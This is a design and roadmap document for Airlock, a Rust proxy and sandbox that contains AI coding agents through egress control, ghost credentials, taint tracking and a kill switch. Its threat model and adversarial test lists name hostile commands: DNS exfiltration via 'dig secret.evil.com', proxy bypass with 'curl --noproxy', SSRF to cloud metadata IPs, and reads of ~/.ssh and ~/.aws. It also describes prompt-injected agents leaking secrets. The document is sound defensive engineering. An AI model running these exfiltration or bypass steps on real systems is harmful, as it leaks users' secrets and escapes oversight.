# Airlock — Zero-Trust Egress & Identity Tunnel for AI Agents

> **Purpose of this document:** This is the master context, architecture, verification blueprint, and implementation plan for **Airlock**. It is written to give human developers and AI coding assistants a clear, unambiguous specification to build v1 cleanly in **Rust** while keeping the data model and verification pipeline ready for v2 autonomous agent fleets.

---

## 1. Project Overview

**Airlock** is a lightweight, per-process Zero-Trust egress gateway and network sandbox built specifically **for AI agents** (coding assistants like Claude Code, Codex, OpenCode, Cursor, and headless autonomous CI bots).

### The Problem
AI agents run with developer shell permissions, real API keys, and broad outbound internet access. Traditional VPNs and firewalls cannot stop prompt-injected or misbehaving agents from:
1. Stealing raw API keys from environment variables or `.env` files.
2. Exfiltrating private data via raw sockets or DNS tunneling (`dig secret.evil.com`).
3. Combining private internal data with untrusted external input (the **"Lethal Trifecta"**) and silently leaking secrets via `POST`, `GET` query params, or MCP tool calls.
4. Looping uncontrollably when blocked, burning LLM tokens, or exhausting API budgets.

### The Solution (Simple v1)
A developer, CI pipeline, or parent orchestrator agent wraps an agent in a single CLI command:
```bash
airlock run --policy ./airlock.yaml -- claude
```
Airlock traps the agent **and all of its child processes** (shells, scripts, `git`, local stdio MCP servers), blocks raw bypasses and DNS leaks, swaps fake **Ghost Credentials** for real secrets at the local proxy, tracks session taint and budgets, returns **agent-readable block diagnostics**, and provides an instant, unbypassable kill switch.

---

## 2. Core Principles & Non-Goals (Keep v1 Simple)

### Design Principles
- **5-Minute DX:** Single static Rust binary (`airlock`) to run locally or in CI. Ships with starter agent presets (`claude-code`, `codex`, `opencode`) and `--audit` observe mode to discover policies automatically.
- **Built for AI Agents (Inside and Outside):**
  - Agents *inside* Airlock get zero-buffer SSE/WebSocket streaming, LLM traffic separated from external egress byte caps, MCP JSON-RPC tool-level filtering, and structured `403` responses explaining *why* a call was blocked so they don't retry-loop.
  - Orchestrators/CI *driving* Airlock get `--json` structured event streams, distinct exit codes, and headless fail-closed defaults.
- **Unbypassable by the Agent:** The agent never holds real secrets, never touches the ephemeral CA private key, cannot reach Airlock's host-only control socket, and cannot make direct outbound network or DNS calls outside the local proxy.
- **Pure Verified Core + Thin Impure Shell:** The policy, taint, and budget engine (`airlock-core`) is 100% pure, deterministic, safe Rust (`#![forbid(unsafe_code)]`) that compiles natively and to **WASM** for Cloudflare Workers—while the impure I/O wrapper (`airlock-proxy` / `airlock-sandbox`) is explicitly tested for **liveness, timeouts, concurrency, and fault tolerance**.
- **Local Data Plane, Optional Cloud Control Plane:** TLS termination, secret swapping, and upstream traffic stay **local** (private code and real API keys never transit a third-party cloud worker). Cloudflare Workers + Durable Objects act strictly as the **Control Plane** (policy sync, taint/audit metadata, remote approvals, instant kill switch).
- **Future-Proof Data Model:** Every session tracks `task_id`, `delegation_chain`, `taint_state`, and `budget` so v2 autonomous fleets plug in without a rewrite.

### Explicit Non-Goals for v1 (Do NOT Build Yet)
- No custom macOS System Extensions (`NETransparentProxyProvider`) or Windows WFP kernel drivers (use Linux namespaces + macOS `sandbox-exec` for v1).
- No transparent L3/TUN or Fake-IP DNS proxying in v1—use an **explicit local proxy** (`HTTP_PROXY` / `HTTPS_PROXY`) covering **HTTP/HTTPS/WebSockets/SSE** while the OS sandbox blocks all direct sockets & DNS. (Raw TCP/database protocols like Postgres/Redis move to v1.5 via SOCKS5/transparent proxy.)
- No custom multi-region WireGuard PoP infrastructure.
- No full enterprise web dashboard or SSO/SAML (CLI live-tail / `--json` logs + YAML policies first).
- No LLM-based Supervisor Oracle yet (build the pluggable `REQUIRE_APPROVAL` interface; use deterministic rules + fail-closed/CLI/webhook approval in v1).

---

## 3. High-Level Architecture (v1)

```text
[ Developer Laptop / Linux CI / Orchestrator ]
  └── Airlock CLI (`airlock run --policy ./airlock.yaml -- <agent>`)
       │
       ├── Host-Only Control Plane & State (unreachable from sandboxed child)
       │    • Process hardened (`PR_SET_DUMPABLE(0)` on Linux) so child cannot `ptrace` / read `/proc`
       │    • Holds real secrets & ephemeral Root CA private key in RAM only (`zeroize` on drop)
       │    • Local control Unix socket (host-only perms / auth token) for `airlock kill`
       │
       ├── Local Enforcer Proxy (Data Plane — Tokio + Hyper + Rustls)
       │    • Explicit HTTP/HTTPS/WS proxy with per-session `Proxy-Authorization` token
       │    • Mandatory TLS inside `CONNECT` (no blind passthrough); strict `CONNECT == SNI == Host`
       │    • Resolve-once DNS + IP validation blocking SSRF (`169.254.169.254`, loopback, RFC1918,
       │      and IPv4-mapped IPv6 `::ffff:169.254.169.254`); strips `Alt-Svc` (QUIC/H3) headers
       │    • Strict path canonicalization (rejects `..`, `%2e`, `%2f`, `\`, `\0`)
       │    • Strict MCP L7 inspection (fails closed on invalid/batched/duplicate-key/compressed bodies;
       │      inspects `tools/call`, `resources/read`, `prompts/get`, `sampling/createMessage`)
       │    • Zero-buffer SSE & WebSocket streaming with incremental chunk-level byte accounting
       │    • Per-host on-the-fly TLS MITM (bounded LRU cert cache)
       │    • Ghost Credential swap (headers, URL, Basic Auth Base64) + response & `Location` scrubbing
       │    • Foreign-credential rejection on `trusted_infra` / secret-protected hosts
       │    • Active connection/WebSocket revocation on `LOCKED_DOWN` transition
       │    • Smoking-gun leak detector (ghost token to non-allowed host -> DENY + kill)
       │    • Evaluates pure `airlock-core` policy/taint/budget engine
       │    • Structured agent-readable HTTP 403 errors + consecutive-deny circuit breaker
       │    • Strict connect/handshake/read/RPC timeouts & header/body/concurrency caps (bounded liveness)
       │
       └── Sandboxed Agent + All Subprocesses (shells, git, stdio MCP servers)
            • Linux: unprivileged `CLONE_NEWUSER | CLONE_NEWNET | CLONE_NEWPID | CLONE_NEWNS | CLONE_NEWIPC`
              - Fresh `/proc` mount + masked host sockets (`/var/run/docker.sock`, `/run/systemd/resolve`,
                D-Bus, `$XDG_RUNTIME_DIR`) + stripped `$SSH_AUTH_SOCK`/`$DISPLAY`/`$WAYLAND_DISPLAY`
              - Brings up `lo` inside netns; in-netns TCP->UDS bridge uses an inherited pre-connected fd
                to the host proxy (no host socket path exposed to the agent)
              - **Landlock LSM** (zero root): writes restricted to workspace + isolated temp dir;
                protects `.git/config`, `.git/hooks`, `airlock.yaml`, `.envrc`, `.mcp.json`,
                `.vscode/tasks.json`, `.claude/settings.json`; denies reads of `~/.ssh`, `~/.aws`,
                `~/.gnupg`, `~/.kube`, `~/.netrc`, `~/.config/gh`, `airlock.yaml`
              - Ephemeral per-session tool caches (`CARGO_HOME`, `NPM_CONFIG_CACHE`, `PIP_CACHE_DIR`,
                `TMPDIR`) prevent poisoning shared host caches
              - Minimal **seccomp-bpf** filter blocking `ptrace`, `process_vm_*`, `bpf`, `keyctl`,
                and non-`AF_UNIX`/`AF_INET`/`AF_INET6` socket families
              - Blocks all raw TCP/UDP/ICMP/IPv6 sockets & DNS tunneling (`dig`); PID namespace reaps `setsid()`
            • macOS: `sandbox-exec` Seatbelt profile
              - Denies all IPv4/IPv6 outbound network except `127.0.0.1:<exact_proxy_port>` (blocks other localhost ports)
              - Blocks `mDNSResponder`, LaunchServices (`open`), AppleEvents (`osascript`), & Pasteboard IPC
              - Restricts file writes to workspace + isolated temp dir (protects `.git/config` & auto-exec files);
                denies reads of host credential dirs
            • Post-run persistence audit: flags any edits to build/CI auto-exec files during `LOCKED_DOWN`
            • Injected env: `HTTP_PROXY`, `HTTPS_PROXY` (with session auth), Ghost Tokens (`al_ghost_...`),
              CA bundle (`SSL_CERT_FILE`, `NODE_EXTRA_CA_CERTS`, `REQUESTS_CA_BUNDLE`,
              `CURL_CA_BUNDLE`, `GIT_SSL_CAINFO`, `AWS_CA_BUNDLE`)
                 │
                 ▼ (Optional Milestone 4 — Metadata & Control Only over TLS 1.3 HTTPS/WS)
[ Airlock Gateway — Cloudflare Worker + Durable Object (Control Plane Only) ]
  • Runs `airlock-core` compiled to WASM (single source of truth)
  • Role-separated session JWTs (`enforcer` token cannot self-approve or reset taint; only `approver` can)
  • Signed, monotonic policy bundles (Ed25519 verified locally against pinned org pubkey)
  • Query-stripped, hash-chained audit logs (`event_seq` idempotency against out-of-order retries)
  • Heartbeat-leased WebSocket kill switch: fails closed if lease/ACK expires (standalone `--local` needs no cloud)
```

---

## 4. Core Data Models & Policy Schema (v1 + v2 Ready)

Keep these core schemas defined once in `airlock-core` (Rust structs with `serde`, serialized to JSON/WASM for Cloudflare Workers):

### Session State & Taint Lattice
Instead of an ambiguous linear taint sequence, taint is modeled as a **symmetric 4-state lattice** derived from two monotonic flags (`private_loaded`, `untrusted_seen`):

```rust
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum TaintState {
    Clean,          // private_loaded = false, untrusted_seen = false
    PrivateOnly,    // private_loaded = true,  untrusted_seen = false
    UntrustedOnly,  // private_loaded = false, untrusted_seen = true
    LockedDown,     // private_loaded = true,  untrusted_seen = true
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AutonomyBudget {
    pub max_requests: u64,
    pub used_requests: u64,
    /// Egress cap for non-LLM external hosts (separate from LLM context traffic)
    pub max_external_egress_bytes: u64,
    pub used_external_egress_bytes: u64,
    /// Separate tracking/optional cap for trusted LLM provider traffic
    pub max_llm_egress_bytes: Option<u64>,
    pub used_llm_egress_bytes: u64,
    pub max_consecutive_denies: u32,
    pub consecutive_denies: u32,
    pub max_cost_usd_micros: Option<u64>,
    pub used_cost_usd_micros: u64,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AgentSession {
    pub session_id: String,         // Generated from OS CSPRNG (fork-safe)
    pub task_id: String,
    pub owner_id: String,
    pub agent_id: String,
    pub delegation_chain: Vec<String>, // [owner_id, agent_id] in v1; multi-hop in v2
    pub taint_state: TaintState,
    pub budget: AutonomyBudget,
    pub killed: bool,
    pub created_at_ms: u64,
}
```

### Pluggable Authorization Decision
```rust
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "action", rename_all = "SCREAMING_SNAKE_CASE")]
pub enum AuthDecision {
    Allow {
        swap_secrets: Vec<String>, // Secret rule IDs authorized for this host
    },
    Deny {
        code: DenyCode,            // e.g. LockdownDenied, GhostTokenLeak, BudgetExceeded
        rule: String,
        reason: String,
        agent_guidance: String,    // Explicit "do not retry/bypass" instruction
        trigger_kill: bool,
    },
    RequireApproval {
        rule: String,
        reason: String,
    }, // v1: fail-closed headless / CLI or webhook; v2: Supervisor Oracle
}
```

### Example Policy File (`airlock.yaml`)
```yaml
version: 1
agent: claude-code
preset: claude-code           # Optional built-in baseline for trusted LLM/tool hosts
initial_taint: PRIVATE_ONLY   # Recommended when running inside a private local git repo

budget:
  max_requests: 500
  max_external_egress_mb: 25  # Excludes trusted_infra LLM prompt context
  max_llm_egress_mb: 500      # Optional separate cap for LLM providers
  max_consecutive_denies: 8   # Trips kill switch if agent gets stuck in a retry loop

secrets:
  ANTHROPIC_API_KEY:
    source_env: "REAL_ANTHROPIC_API_KEY"
    ghost_prefix: "sk-ant-alghost-"
    allowed_hosts: ["api.anthropic.com"]
    reject_foreign_credentials: true  # Blocks attacker-key exfil through trusted LLM API
  GITHUB_TOKEN:
    source_env: "REAL_GITHUB_TOKEN" # Read by host Airlock, stripped from child env
    ghost_prefix: "al_ghost_gh_"    # Configurable (can match SDK prefixes if required)
    allowed_hosts: ["api.github.com", "github.com"]
    allow_basic_auth: true          # Handles `git` HTTPS Basic Auth Base64 encoding
    reject_foreign_credentials: true

filesystem:
  writable: ["./"]                  # Workspace only (+ Airlock isolated temp dir)
  isolate_tool_caches: true         # Redirects CARGO_HOME/NPM/PIP caches to ephemeral session dir
  deny_write:
    - ".git/config"                 # Prevents `core.hooksPath` / `core.fsmonitor` / `core.sshCommand` bypass
    - ".git/hooks"
    - "airlock.yaml"
    - ".envrc"
    - ".mcp.json"
    - ".vscode/tasks.json"
    - ".claude/settings.json"
  deny_read:
    - "~/.ssh"
    - "~/.aws"
    - "~/.gnupg"
    - "~/.kube"
    - "~/.netrc"
    - "~/.config/gh"

rules:
  # Neither private nor untrusted — pinned to specific inference paths & user's own ghost key
  trusted_infra:
    - host: "api.anthropic.com"
      path_prefix: "/v1/messages"
      require_secret: "ANTHROPIC_API_KEY"
    - host: "api.openai.com"
      path_prefix: "/v1/responses"

  private_sources:
    - host: "staging-api.internal"
      allow_private_ip: true        # Explicit opt-in; RFC1918/metadata IPs blocked by default
    - host: "api.github.com"
      path_prefix: "/repos/my-org/"
    - host: "github.com"
      path_prefix: "/my-org/"       # Prevents `git push` to an attacker's GitHub repo

  # Package registries are NEVER trusted_infra (read-only GET; downloading marks untrusted_seen)
  package_registries:
    - host: "crates.io"
      methods: ["GET"]
      taints_as: UNTRUSTED
    - host: "registry.npmjs.org"
      methods: ["GET"]
      taints_as: UNTRUSTED

  untrusted_sources:
    - host: "*" # Any non-trusted, non-private external host sets untrusted_seen = true

  mcp:
    # Strict L7 JSON-RPC rules for remote MCP endpoints (fails closed on malformed/batched/unknown encoding)
    - host: "mcp.internal.dev"
      allow_tools: ["github.get_issue", "docs.search"]
      taint_tools_as_untrusted: ["github.get_issue"] # External issue comments carry prompt-injection risk
      deny_methods: ["sampling/createMessage"]       # Blocks LLM-to-LLM data smuggling
      deny_tools_on_lockdown: ["github.create_pr", "slack.post_message"]

  on_lockdown:
    # Explicit allowlist enforced when private_loaded && untrusted_seen
    # Blocks both POST and GET?data=... exfiltration to any unlisted host
    allow:
      - host: "api.anthropic.com"
        methods: ["POST", "GET"]
      - host: "api.openai.com"
        methods: ["POST", "GET"]
      - host: "api.github.com"
        path_prefix: "/repos/my-org/"
        methods: ["GET"]
```

---

## 5. Tech Stack & Repository Structure

- **Core, Proxy, Sandbox & CLI:** **Rust** (single static binary, memory safety, audited `rustls` crypto, clean Linux syscall control, native WASM target for Cloudflare Workers).
  - Crates: `tokio`, `hyper` (v1), `rustls`, `rcgen`, `clap`, `serde`, `serde_yml`, `nix`/`libc`, `landlock`, `seccompiler`, `zeroize`, `getrandom`, `tracing`.
- **Cloud Control Plane (Milestone 4):** **TypeScript** thin wrapper on **Cloudflare Workers + Durable Objects** executing **`airlock-core` compiled to WASM** (zero policy drift between local and cloud).
- **Standalone Local Mode:** `--local` works out of the box with zero cloud account or external dependencies.

```text
airlock/
├── airlock_project_plan.md     # This master plan
├── SPEC.md                     # Formal safety, liveness & environment specification
├── airlock.example.yaml        # Sample policy configuration
├── Cargo.toml                  # Rust workspace manifest
├── crates/
│   ├── airlock-core/           # Pure, `#![forbid(unsafe_code)]`, WASM-ready brain
│   │   ├── src/
│   │   │   ├── policy.rs       # YAML schema, presets, matcher
│   │   │   ├── taint.rs        # Symmetric 4-state taint lattice
│   │   │   ├── budget.rs       # Separate LLM/external egress & retry circuit breaker
│   │   │   ├── mcp.rs          # MCP JSON-RPC `tools/call` inspector
│   │   │   ├── secret.rs       # Ghost token generator (OsRng), swap & leak detector
│   │   │   └── engine.rs       # Pure `evaluate(session, req) -> (AuthDecision, next)`
│   │   └── proofs/             # Kani proof harnesses (+ future Aeneas/Lean 4 proofs)
│   ├── airlock-proxy/          # Tokio/Hyper/Rustls streaming MITM proxy + ephemeral CA
│   ├── airlock-sandbox/        # Linux netns/userns/pidns + UDS bridge; macOS sandbox-exec
│   └── airlock-cli/            # `airlock run`, `airlock kill`, `--audit`, `--json`
├── gateway/                    # Milestone 4: Cloudflare Worker + Durable Object (TS + WASM)
│   ├── src/
│   │   ├── index.ts            # Worker HTTP/WS control-plane entrypoint
│   │   └── session-do.ts       # Durable Object loading `airlock-core` WASM
│   └── wrangler.toml
└── tests/
    ├── simulation/             # Shuttle concurrency & Turmoil fault-injection suites
    └── scenarios/              # Adversarial E2E tests (exfil, DNS, setsid, retry loops)
```

---

## 6. Verification & Correctness Strategy

Because Airlock is a security boundary developed with AI coding assistants, we use a multi-layered correctness methodology that combines a formally verifiable pure core (for **safety**) with concurrency, timeout, and fault-injection verification of the I/O shell (for **liveness** and eliminating specification gaps).

### 6.1 Specification First (`SPEC.md`)
Before implementing each milestone, codify three explicit sections in `SPEC.md`:
1. **Safety Invariants ("something bad never happens"):**
   - **S1 (Zero Secret Leakage):** A real secret value is never sent to any host outside `allowed_hosts`, never echoed unredacted in proxy logs/errors, and never written to disk.
   - **S2 (Monotonic Taint Lattice):** Once `private_loaded && untrusted_seen` holds, `taint_state == LockedDown` until an explicit host-authenticated override occurs.
   - **S3 (Lockdown Containment):** When `taint_state == LockedDown`, `evaluate()` never returns `Allow` for any host/path/method/MCP tool outside `on_lockdown.allow`.
   - **S4 (Kill & Budget Finality):** Once `killed == true`, a budget is exceeded, or `consecutive_denies >= max_consecutive_denies`, `evaluate()` never returns `Allow`.
   - **S5 (Fork-Safe Entropy):** Session IDs and ghost tokens are generated exclusively from OS CSPRNG (`getrandom` / `OsRng`), never a userspace PRNG that can duplicate across `fork()`.
   - **S6 (Sandbox Network Isolation):** No child process can make direct TCP/UDP/DNS calls, reach non-proxy localhost ports, or access Airlock's control socket / CA private key / host `/proc`.
   - **S7 (Anti-SSRF & DNS Rebinding):** Upstream connections resolve DNS once and validate the resolved IP before dialing; loopback (`127.0.0.0/8`, `::1`), link-local / cloud metadata (`169.254.0.0/16`, `fe80::/10`), private RFC1918/ULA ranges, and IPv4-mapped IPv6 equivalents (`::ffff:169.254.169.254`, `::ffff:127.0.0.1`) are denied unless explicitly opted in per rule.
   - **S8 (Canonical Framing, MCP Strictness & Identity Binding):** `CONNECT` host == TLS SNI == HTTP `Host` header (mismatch triggers `DENY` + kill); paths containing `..`, `%2e`, `%2f`, `\`, or `\0` are rejected before rule matching; blind non-TLS `CONNECT` passthrough is forbidden; configured MCP endpoints fail closed on unparseable JSON-RPC, duplicate keys, uninspected batch elements, or unsupported/zip-bomb `Content-Encoding`.
   - **S9 (Credential Pinning & Per-Tool Tainting):** Secret-protected and `trusted_infra` hosts reject foreign/non-ghost credentials; `github.com` / package registries cannot be abused for cross-org pushes or publishing; tools/endpoints carrying external user content (e.g., `github.get_issue`, package registries) mark `untrusted_seen = true` even on internal/org hosts.
   - **S10 (Active Stream Revocation & Incremental Accounting):** Entering `LOCKED_DOWN` immediately severs active keep-alive and WebSocket connections to non-allowlisted hosts; streaming egress bytes are counted and enforced per chunk, never post-hoc.
   - **S11 (Filesystem, Cache & Host-IPC Confinement):** Sandboxed processes cannot write outside the workspace and isolated temp dir, cannot modify `.git/config`, `.git/hooks`, `airlock.yaml`, or auto-exec configs (`.envrc`, `.mcp.json`, `.vscode/tasks.json`, `.claude/settings.json`), cannot poison shared host tool caches (`~/.cargo`, `~/.npm`, `~/.cache/pip`), cannot read host credential stores (`~/.ssh`, `~/.aws`, etc.), and cannot reach host IPC sockets (`docker.sock`, `systemd-resolved`, D-Bus, X11/Wayland, macOS LaunchServices/AppleEvents).
   - **S12 (Control-Plane Privilege Separation & Policy Integrity):** Enforcer session tokens can never self-approve or reset taint; remote policies require valid Ed25519 signatures and monotonic versions; cloud audit metadata strips query strings and uses hash-chained `event_seq` idempotency.
2. **Liveness & Timeousness Properties ("something good eventually happens"):**
   - **L1 (Mandatory Bounded Timeouts):** Every upstream TCP connect, TLS handshake, HTTP header read, and remote control-plane RPC enforces an explicit timeout; streaming SSE/WS responses enforce configurable first-byte and idle timeouts without buffering chunks.
   - **L2 (Bounded Kill Latency):** Triggering the kill switch drops all active proxy streams and terminates the entire child process tree within a bounded deadline (e.g., `< 500ms`), even with hung upstreams or `setsid()` subprocesses.
   - **L3 (Drop-Safety & Resource Cleanup):** Cancelling async tasks, panicking, or receiving `SIGINT`/`SIGTERM` always removes temporary CA files and UDS sockets and leaves zero orphaned child processes.
   - **L4 (Predictable Control-Plane Degradation & Kill Lease):** Network partitions, packet reorderings, stalled kill-switch WebSockets (missed heartbeat lease ACK), or timeouts talking to the Cloudflare Durable Object fail closed within the bounded timeout without deadlocking the local proxy.
3. **Explicit Environment Assumptions:** Document OS/kernel requirements (e.g., Linux unprivileged `userns` / Ubuntu 24.04+ AppArmor `userns` notes, macOS `sandbox-exec` + `mDNSResponder` IPC denial, local filesystem readability boundaries).

### 6.2 Multi-Layered Rust Verification Stack
Verify **both** the pure core (for safety) **and** the impure I/O wrapper (for liveness and concurrency):

| Layer | Tooling | Target | What It Catches |
| :--- | :--- | :--- | :--- |
| **1. Static Safety** | Safe Rust (`#![forbid(unsafe_code)]`), `clippy` | `airlock-core`, `airlock-proxy` | Memory safety, data races, unwrap/panic risks (minimal `unsafe` isolated to `airlock-sandbox`). |
| **2. Property Testing** | `proptest` | `airlock-core` | Arbitrary traces of requests, taint transitions, path traversals, Basic Auth/URL ghost-token encodings, foreign credentials, budgets, and MCP payloads violating S1–S5/S8/S9. |
| **3. Fuzzing** | `cargo-fuzz` | HTTP/MCP parsers, secret swapper, YAML loader | Malformed/adversarial payloads from agents causing panics, smuggling, or bypasses. |
| **4. Mutation Testing** | `cargo-mutants` | `airlock-core` | Weak tests that fail to kill subtle logic regressions (e.g., inverted allowlist checks or off-by-one budget caps). |
| **5. Concurrency & Drop Safety** | `shuttle` | Session state locks, kill switch, proxy task lifecycle | Interleaving races (e.g., two concurrent requests bypassing a budget/taint transition) and resource leaks on future drop/cancellation. |
| **6. Fault-Injection Simulation** | `turmoil` / fault-injecting harness | `airlock-proxy` + control-plane client | **Liveness and timeousness bugs:** hung upstreams, half-open SSE streams, packet reorderings, and remote gateway timeouts. |
| **7. Formal Verification** | `Kani` (v1) → optional `Aeneas` + `Lean 4` / `Veil` (v1.5/v2) | Pure `airlock-core` state machine & policy evaluator | Machine-checked mathematical proofs of panic-freedom and safety invariants S1–S4/S8/S9 across *all* possible inputs. |
| **8. Adversarial E2E** | `tests/scenarios/` | Full `airlock` binary + real OS sandbox | Real `curl --noproxy '*'`, raw sockets, `dig`, SSRF (`169.254.169.254`), `../` traversal, foreign LLM key exfil, host sockets/Landlock, open-WS revocation, `setsid()` escape, and retry-loop kills. |

---

## 7. Phased Implementation Roadmap

### Milestone 0: Specification & Workspace Scaffold (Days 1–2)
- [ ] Write `SPEC.md` defining Safety Invariants (S1–S12), Liveness Properties (L1–L4), exit codes, and `403` error schema.
- [ ] Initialize Cargo workspace (`airlock-core`, `airlock-proxy`, `airlock-sandbox`, `airlock-cli`) with `#![forbid(unsafe_code)]` on core/proxy and CI verification scripts.

### Milestone 1: Pure Core + Streaming Proxy + Ghost Credentials (Week 1–2)
- [ ] Implement `airlock-core` YAML policy parser, starter agent presets, strict path canonicalization (S8), and pure `evaluate()` engine.
- [ ] Implement ephemeral in-memory Root CA (`rcgen`, `zeroize` on drop) + combined temp CA bundle (`0600`, cleaned on drop) + polyglot CA env injection.
- [ ] Implement zero-buffer streaming HTTP/HTTPS/WS MITM proxy (`tokio` + `hyper` + `rustls`) with per-session `Proxy-Authorization`, `CONNECT == SNI == Host`, resolve-once anti-SSRF IP validation including `::ffff:*` (S7), `Alt-Svc` stripping, mandatory timeouts (L1), and bounded LRU cert cache / header limits.
- [ ] Implement Ghost Credential injection (`OsRng`, `zeroize`), host-scoped swapping (headers, URL, Basic Auth Base64), foreign-credential rejection on `trusted_infra` (S9), smoking-gun leak detection, and response + `Location` scrubbing.
- [ ] Implement `airlock run` with `--audit` observe mode, `--json` logs, and structured agent-readable `403` responses.
- [ ] **Verification Gate:** `proptest` invariants S1/S5/S7/S8/S9, `cargo-mutants` on `airlock-core`, SSE streaming + ghost-leak + SSRF (`169.254.169.254` & `::ffff:169.254.169.254`) + path-traversal (`../`) + foreign-API-key E2E scenario tests.

### Milestone 2: Unbypassable OS Sandbox, Filesystem & IPC Hardening (Week 3)
- [ ] **Linux (first):** Implement `airlock-sandbox` using `CLONE_NEWUSER | CLONE_NEWNET | CLONE_NEWPID | CLONE_NEWNS | CLONE_NEWIPC`, fresh `/proc`, host socket masking, `PR_SET_DUMPABLE(0)` on host Airlock, inherited pre-connected loopback-to-UDS bridge fd, ephemeral session tool caches, **Landlock LSM** filesystem confinement protecting `.git/config`, `.git/hooks`, auto-exec configs, and host credential stores (S11), and minimal **seccomp-bpf** filter.
- [ ] **macOS (second):** Implement `sandbox-exec` Seatbelt profile allowing only `127.0.0.1:<exact_proxy_port>` (denying IPv4/IPv6 + other localhost ports), blocking `mDNSResponder`, LaunchServices (`open`), AppleEvents (`osascript`), & Pasteboard IPC, and enforcing workspace-only writes + `.git/config`/auto-exec/credential-dir protections.
- [ ] Add post-run persistence warning if build/CI files (`.github/workflows/*`, `package.json`, `build.rs`) changed during a `LOCKED_DOWN` session.
- [ ] **Verification Gate:** Adversarial E2E tests proving `curl --noproxy '*'`, raw TCP/UDP/IPv6 sockets, `dig secret.evil.com`, host sockets (`docker.sock` / `systemd-resolved`), `/proc` inspection, editing `.git/config` / `.git/hooks` / `.mcp.json` / `~/.bashrc` / `airlock.yaml`, poisoning `~/.cargo`, reading `~/.ssh`, and hitting the control socket all fail.

### Milestone 3: Taint Lattice, MCP Inspection, Budgets & Kill Switch (Week 4)
- [ ] Implement symmetric 4-state taint lattice (`Clean`, `PrivateOnly`, `UntrustedOnly`, `LockedDown`) with `trusted_infra`, `initial_taint`, per-tool/registry `taints_as: UNTRUSTED`, and immediate active connection/WebSocket revocation on `LOCKED_DOWN` (S10).
- [ ] Implement strict remote MCP JSON-RPC inspection (`airlock-core/src/mcp.rs`) covering `tools/call`, `resources/read`, `prompts/get`, `sampling/createMessage`, batch arrays, duplicate keys, and compressed request bodies with bounded decompression caps (S8).
- [ ] Implement separate external vs. LLM egress budgets (incremental chunk-level enforcement, S10) and consecutive-deny retry-loop circuit breaker.
- [ ] Implement instant kill switch (`Ctrl+C`, budget/leak trip, host-only `airlock kill <session_id>`) dropping active sockets and `SIGKILL`ing the entire child tree within `< 500ms`.
- [ ] **Verification Gate:** `Kani` proof harnesses for S1–S4/S8/S9 in `airlock-core`, `shuttle` concurrency & drop-safety tests, `turmoil`/fault-injection liveness tests (hung upstream, stalled SSE, kill under load), `cargo-fuzz` on MCP/HTTP/secret parsers, and full Lethal Trifecta + MCP batch/gzip smuggling + open-WebSocket revocation + `setsid()` kill E2E scenarios.

### Milestone 4: Cloudflare Durable Object Control Plane (Week 5–6)
- [ ] Compile `airlock-core` to `wasm32-unknown-unknown` and load it inside `gateway/` (Cloudflare Worker + Durable Object).
- [ ] Implement role-separated session JWTs (`enforcer` vs. `approver`), Ed25519-signed monotonic policy bundles, query-stripped hash-chained audit logs, and `event_seq` idempotency (S12).
- [ ] Enforce fail-closed behavior with bounded RPC timeouts and a heartbeat-leased WebSocket kill switch (L4).
- [ ] **Verification Gate:** `turmoil` fault-injection tests for gateway partitions, packet reorderings, stalled kill-switch heartbeats, and policy downgrade/replay attempts (S12/L4); WASM vs. native conformance tests.

### Future (v2 — Autonomous Fleets & High-Assurance Proofs)
- [ ] Multi-hop Agent-to-Agent (A2A) cryptographic delegation tokens with scope attenuation.
- [ ] Tier-2 Supervisor Oracle LLM (e.g., via BAML / structured outputs) for unattended `REQUIRE_APPROVAL` decisions.
- [ ] Non-HTTP TCP / database protocol support (SOCKS5 / transparent proxy for Postgres/Redis).
- [ ] Full **Aeneas → Lean 4** functional proofs of `airlock-core` and **Veil** model checking for distributed A2A delegation protocols.
- [ ] Native macOS `NETransparentProxyProvider` / Linux eBPF (`aya`) background daemon.

---

## 8. Instructions for AI Coding Assistants

When developing **Airlock**:
1. **Spec before code:** Update `SPEC.md` whenever changing security invariants, taint transitions, timeout bounds, or exit codes.
2. **Preserve the pure core boundary:** Keep `airlock-core` 100% pure, deterministic, `#![forbid(unsafe_code)]`, with zero I/O, zero wall-clock calls, and zero ambient RNG. Pass inputs and entropy explicitly so `proptest`, `Kani`, `Aeneas`, and WASM work seamlessly.
3. **Never log or persist real secrets or CA private keys:** Always redact secrets to ghost prefixes in logs/errors; keep real secrets and the ephemeral CA private key strictly in host RAM.
4. **Verify safety AND liveness at every milestone:** Do not stop at happy-path unit tests—run `proptest`, `cargo-mutants`, concurrency/fault tests, and adversarial E2E scenarios for every milestone. Every network/IPC operation in `airlock-proxy` must have an explicit timeout.
5. **Optimize error messages for AI agents:** Every `403` denial must return structured, unambiguous JSON explaining which rule/taint state triggered the block and instructing the agent not to retry or attempt bypasses.
